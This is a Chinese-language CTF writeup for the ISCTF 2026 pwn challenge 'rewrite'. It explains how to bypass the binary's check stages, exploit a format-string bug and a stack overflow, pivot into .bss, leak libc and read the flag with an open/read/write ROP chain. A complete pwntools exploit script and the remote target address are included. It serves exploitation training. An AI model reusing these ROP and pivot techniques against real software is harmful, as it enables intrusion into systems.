# ISCTF 2026 — Pwn「rewrite」Writeup

## Flag

```
ISCTF{870522639312582c96383f310304277c}
```

远程 `nc 110.42.47.164 28217`，flag 在容器工作目录的相对路径 `flag` 下（不是 `/flag`）。

---

## 一、附件侦察

```
rewrite.zip
└── rewrite    17416 B
```

```bash
$ checksec ./rewrite
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```

四条信息全部有利：

| 特性 | 影响 |
|---|---|
| No PIE | `.text` / `.plt` / `.bss` 地址全部固定，ROP 链可以硬编码 |
| No canary | `run_stack_pivot` 的 16 字节栈溢出可以直接覆盖 saved rbp + ret |
| Partial RELRO | GOT 可写（虽然本题最后用不上） |
| NX | 只能 ROP，不能跳栈执行 |

```bash
$ readelf -l ./rewrite | grep -A1 INTERP
  INTERP  0x0000000000000318  ...
      [Requesting program interpreter: /lib64/ld-linux-x86-64.so.2]
```

注意：附件**没有**带 libc.so.6。程序用的是系统 loader，本地跑的是宿主 glibc（WSL Ubuntu 24.04 = glibc 2.39），远程容器是另一套。所以 exp 里必须**先泄漏 libc 基址再算偏移**，不能硬编码。

段的布局：

```
LOAD 0x400000 / 0x968  R
LOAD 0x401000 / 0x971  R E     ← 全部代码
LOAD 0x402000 / 0x580  R       ← rodata（所有中文串）
LOAD 0x403e10 / 0x2a0+0x4f0 RW ← .got/.data/.bss，可写页 0x404000–0x405000
GNU_STACK RW                   ← NX
```

**可写区只有 0x404000–0x405000 这一页**，后面所有布局设计都被这条限制卡住。

---

## 二、程序流程：五段式

`main` @ `0x4018c5`：

```asm
setvbuf(stdin,  0, 2, 0)
setvbuf(stdout, 0, 2, 0)
setvbuf(stderr, 0, 2, 0)
for (i = 3; i <= 0x3ff; i++) close(i)   ; 关掉所有可能存在的 fd
run_word_gate()        ; 0x4013c1  多级校验之一
run_menu()             ; 0x40166e  菜单：1 存 note / 2 触发 fmt
install_orw_sandbox()  ; 0x40171e  装 seccomp
run_stack_pivot()      ; 0x401898  最后送一个栈溢出
```

三件事值得先记住：

1. `close(3..0x3ff)` 意味着**后面 `open` 拿到的 fd 必然是 3**，ORW 链里 `read(3, ...)` 可以写死。
2. `install_orw_sandbox` 在 pivot **之前**执行，所以溢出发生时沙箱已经在位。
3. `run_word_gate` 在 `run_menu` 之前，所以**每个连接都要先过校验**。

---

## 三、第一级校验：word_gate 与 82 秒 sleep

`run_word_gate` @ `0x4013c1`：

```c
puts("这是你的力量，名为Rewrite，请输入吧：");
n = read_line(rbp-0x60, 0x40);
if (n <= 0) _exit(0);

memcpy(&rbp-0x64, rbp-0x60, min(n, 4));   // 只拷前 4 字节，落到一个 int 里
if (*(char*)&rbp-0x64 != 'R') { puts("wrong word"); _exit(1); }   // cmp dl, al 只比最低字节

int sum = 0;
for (i = 0; i < n; i++)
    sum += buf[i] * (2*i + 1);            // 加权和，add DWORD [rbp-4], eax
puts("或许什么都没有变，随着时间流去，一切都会正常.......");
sleep(sum);
puts("终于到了吗，决定你的道路吧");
```

两个关键点：

- **`cp dl, al` 只比较最低字节**。`expected_word.0` @ `0x402308` 是 `"Rewrite"`，首字节 `'R'` = `0x52`。所以只要输入以 `R` 开头就过。
- **`sum` 是 `sleep()` 的参数**。发 `R` 时 `n=1`，`sum = 0x52 * 1 = 82`，于是 `sleep(82)`。

实测每发一个 `R` 卡 82 秒才回 `终于到了吗，决定你的道路吧`。

```python
io.sendline(b'R')
io.recvuntil('终于到了吗'.encode(), timeout=300)
```

题面说的"多级校验"就是指这个 —— 首字节 + 加权和。加权和本来是用来控制延时的（作者显然期望你构造一个 `sum == 0` 的串），但本地调试时不必费这个劲：写个 `LD_PRELOAD` 桩把 `sleep` 和 `getrandom` 一起打成空操作即可。

**注意：附件没有 libc，本地若想跑 `sum == 0` 的串来绕过 82 秒会算半天，直接 preload 更省事；远程必须老老实实等 82 秒。**

---

## 四、第二级校验：store_note 的 strcmp 与固定长度

`run_menu` 选 `1` 进 `store_note` @ `0x4014be`：

```c
char buf[0x10] = "721";            // [rbp-0x20] = 0x313237, [rbp-0x18] = 0
puts("减少数量吗....:");
read_line(rbp-0x20, 0x10);
if (strcmp(rbp-0x20, "0x20") >= 0) { puts("不要勉强"); return; }   // test eax,eax; js 才继续

puts("rewrite:");
if (read_fully(note /* 0x404100 */, 0x30) != 0x30) _exit(0);      // 必须收满 0x30
if (strlen(note) > 0x30) { puts("too long"); return; }
puts("爽上....下一次.....");
```

三条硬约束：

1. `strcmp(buf, "0x20") < 0` —— 必须**字典序小于** `"0x20"`。实测发 `0` 就行（`"0"` 是 `"0x20"` 的前缀，`strcmp` 返回负）。
2. `read_fully(note, 0x30)` 的返回值必须**恰好 0x30**。`read_fully` 循环读到累计等于 `len` 才返回，所以**必须精确送 0x30 字节**，少一个字节它就提前返回、返回值不是 0x30、程序 `_exit(0)`。这是本题第一个容易踩的坑。
3. `strlen(note) <= 0x30` —— 允许 note 里没有 NUL（因为 `note` @ `0x404100` 后面是 `.bss` 零区，`strlen` 会正常读到 0）。

`note` 是全局 `.bss` 上的 **0x404100，长度 0x200**。它不是栈、不是堆，所以写进去的东西可以跨菜单调用一直活着 —— 这是整个利用链的立足点。

---

## 五、第三级校验：随机数门（1/256，可爆破）

`run_menu` 选 `2` 进 `leak_libc_return_address` @ `0x401635`：

```c
puts("所谓的决定这个东西，现在选让一些东西的同时，也要放弃一些其他的东西。"
     "身体若有一个，前进方向分开的道路有两条。要是往右走的话，就要放弃左边的可能性。"
     "反之亦然。选择这种行为是有着这样的暗示意味呢");
pass_random_gate();
printf(note);        // ← 格式化字符串漏洞
putchar('\n');
```

`pass_random_gate` @ `0x401590`：

```c
loop:
    puts("开始吧：");
    if (read_line(rbp-0x20, 0x20) <= 0) _exit(0);

    unsigned r = random_u32();            // [rbp-0x30]
    unsigned u = strtoul(rbp-0x20, 0, 10); // [rbp-0x34]

    *(uint32_t*)(rbp-0x25) = r;            // random
    *(uint32_t*)(rbp-0x2a) = u;            // user

    if (strcmp(rbp-0x2a, rbp-0x25) != 0) { puts("失败了吗？"); goto loop; }
```

**这里是本题最妙的一处设计。** 两个 DWORD 的位置只差 5 字节：

```
rbp-0x2a .. rbp-0x27   user   的 4 字节
rbp-0x26               user   的尾 NUL      ← 函数开头预置 0
rbp-0x25 .. rbp-0x22   random 的 4 字节
rbp-0x21               random 的尾 NUL      ← 函数开头预置 0
```

所以 `strcmp(&user, &random)` 实际比较的是两个 **NUL 结尾字符串**：

- `user` 串 = user 的 4 字节，遇 0 截断
- `random` 串 = random 的 4 字节，遇 0 截断

`random_u32` @ `0x401377` 用的是 `getrandom(&v, 4, 0)` —— **真随机**，不可预测、不可枚举、不可绕。

但既然比较的是"字符串"，只要两边**都以 0 开头**，比较的就是两个空串，`strcmp("", "") == 0`。

输入 `0` → `strtoul("0") == 0` → `user` 的 4 字节全 0 → `user` 串是 `""`。
`random` 串是 `""` 当且仅当 `random & 0xff == 0`，概率 **1/256**。

于是：**循环发 `0`，平均 256 轮就过。** 实测样本：

```
gate after 59 tries
gate after 179 tries
gate after 268 tries
gate after 326 tries
gate after 367 tries
gate after 703 tries
```

判断"过了"必须有正确判据：**失败时输出 `失败了吗？`，成功时直接进入 `printf(note)` 然后回到菜单打印 `改变世界`**。早期版本只判断"这轮输出里没有 `失败`"就认为成功，结果第一轮收到 `printf(note)` 打印的长提示串就被误判成成功 —— 后面所有数据都被当成 gate 输入吃掉。正确判据是检测菜单头 `改变世界` 出现。

---

## 六、漏洞面汇总

把三个函数看完，漏洞清单只有两条：

| 位置 | 漏洞 | 说明 |
|---|---|---|
| `leak_libc_return_address` | `printf(note)` | note 内容完全可控（store_note 写的 0x30 字节），格式化字符串 |
| `run_stack_pivot` | `read_fully(rbp-0x10, 0x20)` | 0x10 缓冲读 0x20，溢出 0x10 覆盖 saved rbp + ret |

`run_stack_pivot` @ `0x401898`：

```asm
sub  rsp, 0x10
puts("加油:")
read_fully(rbp-0x10, 0x20)    ; 0x10 字节缓冲写 0x20 字节
xor  edi, edi
leave                          ; rbp 已被我们覆盖 → rsp = 我们给的 rbp
ret                            ; 从我们给的 rbp 处弹 RIP
```

`leave` 让 saved rbp 变成栈迁移控制器：`mov rsp, rbp; pop rbp`。所以发

```
'A'*0x10 + p64(NOTE-8) + p64(LEAVE)
```

就会先 `rsp = NOTE-8`，`pop rbp` 吃掉 `NOTE-8`，`ret` 从 `NOTE` 起继续 —— **控制流迁到 note，也就是我们自己写的 0x30 字节**。

先看这个二进制里能用的 gadget（`objdump -d` 核对过字节，注意 `endbr64` 的偏移陷阱）：

```
0x40122a : pop rdi ; ret          （符号 0x401226 pop_rdi_ret 的 endbr64 是 4 字节）
0x401230 : pop rsi ; ret
0x401236 : pop rdx ; ret
0x40123c : pop rax ; ret
0x40120d : pop rbp ; ret
0x401242 : leave ; ret
0x40101a : ret
```

```asm
000000000040123e <leave_ret>:
  40123e:  f3 0f 1e fa    endbr64
  401242:  c9             leave
  401243:  c3             ret
```

`ROPgadget` 报的是 `0x40123e`（endbr64 起点），而真正能当 `leave;ret` 用、且 `ret` 后紧接着下一个 qword 的地址是 **`0x401242`**。同理 `pop rdi` 是 `0x40122a` 而不是 `0x401226`。早前按 `0x401226/0x40122c/0x401232/0x401238/0x40123e` 写的第一版全部偏 4 字节，链整体错位。

沙箱白名单（`install_orw_sandbox` @ `0x40171e` 的 BPF，12 条）：

```
read(0)  write(1)  open(2)  openat(0x101)  close(3)  exit(0x3c)  exit_group(0xe7)  → ALLOW
其它 syscall                                                                        → KILL
```

**没有 execve**，所以 `system("/bin/sh")` 会被 KILL，最终必须 ORW。

---

## 七、三阶段利用链

### stage1：把 pivot 链写进 note

menu 选 1，输入 `0` 过 strcmp，然后精确送 0x30 字节：

```python
c1 = p64(POP_RDI) + p64(NOTE) + p64(POP_RSI) + p64(0x400) + p64(READ_FULLY)
io.send(c1.ljust(0x30, b'\x00'))
```

`leave` 之后 `rsp = NOTE`，所以第一个执行的是 `pop rdi` → `rdi = NOTE`；`pop rsi` → `rsi = 0x400`；`READ_FULLY(NOTE, 0x400)` 读 stage2 进 note。

### stage2：泄漏 libc，再把 stage3 读到 S3

```python
s2  = bytearray(0x400)
c2  = p64(RET) + p64(POP_RDI) + p64(PUTS_GOT) + p64(PUTS)
c2 += p64(POP_RDI) + p64(S3) + p64(POP_RSI) + p64(0x400) + p64(RET) + p64(READ_FULLY)
c2 += p64(POP_RBP) + p64(S3 - 8) + p64(LEAVE)
s2[0x28:0x28+len(c2)] = c2
io.send(bytes(s2))
```

三个细节：

- **`s2[0x28:]` 而不是 `s2[0:]`**。stage2 会被写进 `NOTE`，此时 `0x404100..0x404127` 正是**正在执行的 stage1 链**，从 0 开始写会踩掉自己。`0x28` = stage1 链的长度（5 个 qword），从它之后开始写。
- 链首那个 `RET` 是为 16 字节栈对齐铺的。进 stage2 时 `rsp = NOTE + 0x28`，`NOTE = 0x404100` 是 8 字节对齐但 `+0x28` 后是 `...128`，`≡ 8 (mod 16)`；`puts` 内部的 `movaps` 要求 `rsp ≡ 0 (mod 16)`，所以先垫一个 `ret`。
- `PUTS_GOT = 0x404028`，是 `puts` 的 GOT 项。`puts` 在 `run_word_gate` 早期就被调用过，**GOT 已解析**，所以 `puts@plt` 在这里不会再触发懒绑定。

泄漏结果：

```
leak = b'\n\xc0|H\xedR|\n'
```

`puts` 输出的是 `'\n'` + **6 字节原始指针**，不是可打印 hex。解析必须按二进制切：

```python
m = re.search(rb'\n(.{6})', leak, re.S)
base = u64(m.group(1).ljust(8, b'\x00')) - libc.symbols['puts']
assert base & 0xfff == 0        # 4K 对齐校验
```

早前两版都栽在解析上：一版只判断"输出里没有 6 个可打印字符"就报 "no leak"，实际泄漏一直是成功的。

### stage3：ORW

```python
c3  = p64(RET)
c3 += p64(POP_RDI) + p64(STR) + p64(POP_RSI) + p64(0) + p64(POP_RDX) + p64(0) + p64(OPEN)
c3 += p64(POP_RDI) + p64(3)   + p64(POP_RSI) + p64(BUF) + p64(POP_RDX) + p64(0x100) + p64(READ)
c3 += p64(POP_RDI) + p64(1)   + p64(POP_RSI) + p64(BUF) + p64(POP_RDX) + p64(0x100) + p64(WRITE)
```

`STR` 放 `"flag"`，`BUF` 是读缓冲。**两个地址都必须在 `S3` 的 0x400 窗口内**，因为它们跟着 stage3 一起送进去：

```python
S3  = 0x404500
STR = 0x404800     # S3 + 0x300
BUF = 0x404880     # S3 + 0x380
blob[STR - S3:STR - S3 + 8] = b'flag\x00\x00\x00\x00'
```

最初把 `STR = 0x404900`（超出 `S3+0x400`），`open` 拿到的是一段没被写入的内存，返回 -1，`read(3,...)` 失败，最后 `write(1,BUF,0x100)` 输出全 0 —— 现象看起来像 "open 没生效"。把 `STR/BUF` 挪进 blob 覆盖范围后立刻正确。

本地实测输出：

```
base 0x71024b000000 align 0x0
s3 sent
OUT b'ISCTF{l0c4l_r3wr1t3_t3st}\n\x00\x00...'
```

---

## 八、完整 exp

```python
#!/usr/bin/env python3
from pwn import *
import sys, time, re

context.arch = 'amd64'
context.log_level = 'error'

HOST, PORT = '110.42.47.164', 28217

POP_RDI    = 0x40122a
POP_RSI    = 0x401230
POP_RDX    = 0x401236
POP_RBP    = 0x40120d
LEAVE      = 0x401242
RET        = 0x40101a
PUTS       = 0x401050
READ_FULLY = 0x401266

PUTS_GOT = 0x404028
NOTE = 0x404100
S3   = 0x404500
STR  = 0x404800
BUF  = 0x404880

GATE = '开始吧：'.encode()
FAIL = '失败'.encode()
MW   = '改变世界'.encode()
MS   = '改变自己'.encode()
DONE = '终于到了吗'.encode()
NEXT = '下一次'.encode()
OIL  = '加油:'.encode()

def build(io, libc):
    io.recvuntil(b'Rewrite', timeout=60)
    io.sendline(b'R')
    io.recvuntil(DONE, timeout=300)             # sleep(82)
    io.recvuntil(MW, timeout=60)

    # 1) pivot 链 -> note
    io.sendline(b'1')
    io.recvuntil('减少数量'.encode(), timeout=60)
    io.sendline(b'0')
    io.recvuntil(b'rewrite:', timeout=60)
    c1 = p64(POP_RDI) + p64(NOTE) + p64(POP_RSI) + p64(0x400) + p64(READ_FULLY)
    io.send(c1.ljust(0x30, b'\x00'))
    io.recvuntil(NEXT, timeout=60)

    # 2) 随机数门爆破
    io.recvuntil(MW, timeout=60)
    io.sendline(b'2')
    io.recvuntil(GATE, timeout=60)
    ok = False
    for i in range(5000):
        io.sendline(b'0')
        buf, end = b'', time.time() + 1.0
        while time.time() < end:
            try: c = io.recv(timeout=0.2)
            except EOFError: c = b''
            if not c: break
            buf += c
            if FAIL in buf: break
            if MW in buf: ok = True; break
        if ok: break
    assert ok, 'gate'

    # 3) 退出菜单 -> pivot
    io.recvuntil(MS, timeout=60)
    io.sendline(b'0')
    io.recvuntil(OIL, timeout=60)
    io.send(b'A'*0x10 + p64(NOTE-8) + p64(LEAVE))

    # 4) stage2
    s2  = bytearray(0x400)
    c2  = p64(RET) + p64(POP_RDI) + p64(PUTS_GOT) + p64(PUTS)
    c2 += p64(POP_RDI) + p64(S3) + p64(POP_RSI) + p64(0x400) + p64(RET) + p64(READ_FULLY)
    c2 += p64(POP_RBP) + p64(S3-8) + p64(LEAVE)
    s2[0x28:0x28+len(c2)] = c2
    io.send(bytes(s2))

    leak, end = b'', time.time() + 10
    while time.time() < end:
        try: c = io.recv(timeout=0.5)
        except EOFError: break
        if not c: break
        leak += c
        if len(leak) >= 9: break
    m = re.search(rb'\n(.{6})', leak, re.S)
    assert m, repr(leak)
    base = u64(m.group(1).ljust(8, b'\x00')) - libc.symbols['puts']
    assert base & 0xfff == 0

    # 5) stage3 ORW
    OPEN  = base + libc.symbols['open']
    READ  = base + libc.symbols['read']
    WRITE = base + libc.symbols['write']
    c3  = p64(RET)
    c3 += p64(POP_RDI)+p64(STR)+p64(POP_RSI)+p64(0)+p64(POP_RDX)+p64(0)+p64(OPEN)
    c3 += p64(POP_RDI)+p64(3)+p64(POP_RSI)+p64(BUF)+p64(POP_RDX)+p64(0x100)+p64(READ)
    c3 += p64(POP_RDI)+p64(1)+p64(POP_RSI)+p64(BUF)+p64(POP_RDX)+p64(0x100)+p64(WRITE)

    blob = bytearray(0x400)
    blob[0:len(c3)] = c3
    blob[STR-S3:STR-S3+8] = b'flag\x00\x00\x00\x00'
    io.send(bytes(blob))

    out, end = b'', time.time() + 8
    while time.time() < end:
        try: c = io.recv(timeout=0.5)
        except EOFError: break
        if not c: break
        out += c
    return out

libc = ELF('./libc.so.6', checksec=False)   # 远程用容器同版本 libc
io = remote(HOST, PORT, timeout=300)
print(build(io, libc)[:80])
```

远程实测：

```
base 0x7852095b0000
RESULT b'ISCTF{870522639312582c96383f310304277c}\x00\x00...'
```

---

## 九、踩坑记录

1. **gadget 偏移偏 4 字节**。`ROPgadget` 给的是 `endbr64` 起点的符号地址，`pop rdi; ret` 实际在 `0x40122a`、`leave; ret` 在 `0x401242`。第一版全部按 `0x401226/0x40123e` 写，整条链错位，表现是"能走到 pivot 但立刻 SIGSEGV"。
2. **`read_fully` 必须收满**。`store_note` 校验返回值 == 0x30，少送一个字节就 `_exit(0)`，现象是"发了数据但没回 `下一次`"。
3. **随机数门的成功判据要认菜单头**。用"输出里没有 `失败`"当判据，会在第一轮把 `printf(note)` 的长提示串误判成成功，后续全部数据被 gate 吃掉。
4. **`printf(note)` 的泄漏是二进制**。`puts` 输出 `'\n' + 6 字节指针`，用"可打印字符串"去解析会一直报 no leak，而泄漏其实一直是成功的。
5. **stage2 要从 `0x28` 开始写**。stage2 落在 `NOTE`，而 `NOTE..NOTE+0x27` 是正在执行的 stage1 链，从 0 写会踩掉自己。
6. **stage3 的字符串必须在 blob 覆盖范围内**。`STR` 放到 `S3+0x400` 之外，`open` 拿到的是未初始化内存，返回 -1，最后输出全 0，看起来像"open 没生效"。
7. **`ret` 对齐要逐调用点核对**。给链首塞一个 `RET` 解决 `movaps` 对齐后，如果同时在链中间也塞 `RET`，会多弹一个 qword，把 `read_fully` 的实参全部错位，进程卡在 read 上直到超时 —— 表现是"进程没死、但也没有任何输出"。
8. **不要试 ret2dlresolve**。这个二进制可写区只有 `0x404000–0x405000` 一页，`_dl_runtime_resolve_xsavec` 在 glibc 2.39 上要往下压 0x400+ 字节的 XSAVE 区，必然撞到不可写页，崩在 `dl-trampoline.h:97`。走 GOT 泄漏 + libc ORW 更稳。
9. **本地调试一定要 preload 桩**。`sleep(82)` 会拖死每一次尝试：

   ```c
   ssize_t getrandom(void *buf, size_t len, unsigned int f){ if(len>=4) *(unsigned int*)buf=0; return len; }
   unsigned int sleep(unsigned int s){ return 0; }
   ```

   ```bash
   gcc -shared -fPIC -o fast/fast.so fast/fast.c
   process(['./rewrite'], env={'LD_PRELOAD': 'fast/fast.so'})
   ```

   这个桩同时把随机数门变成 100% 通过（`random=0` → 两个空串相等）。**远程不能用。**

---

## 十、要点

- **"多级校验"里的随机数是假的**。`strcmp` 比的是两个 DWORD 当字符串，只要两边都是空串就相等。输入 `0` 让 user 侧归零，剩下 1/256 概率等 `random & 0xff == 0`，直接爆破。
- **`sleep(sum)` 只是延时不是阻塞**。首字节 `R` 就能过 word_gate，82 秒纯粹是作者给的时间成本。
- **`leave; ret` 是本题唯一的迁移手段**。`run_stack_pivot` 的 16 字节溢出正好覆盖 saved rbp + ret，`rbp` 直接变成"下一个栈"的指针。
- **可写区只有一页是最大的设计约束**。所有 stage 的落点（`NOTE=0x404100`、`S3=0x404500`、字符串/缓冲）都必须挤进 `0x404000–0x405000`，也因此 ret2dlresolve 不可用。
- **泄漏必须走"已解析的 PLT"**。`puts` 在 word_gate 阶段就被调用过，GOT 已绑定，`puts(PUTS_GOT)` 不会再触发懒绑定，稳。
- **沙箱在 pivot 之前装**。所以链尾绝不能出现 `execve` 或 `system("/bin/sh")`，只能 `open/read/write`。
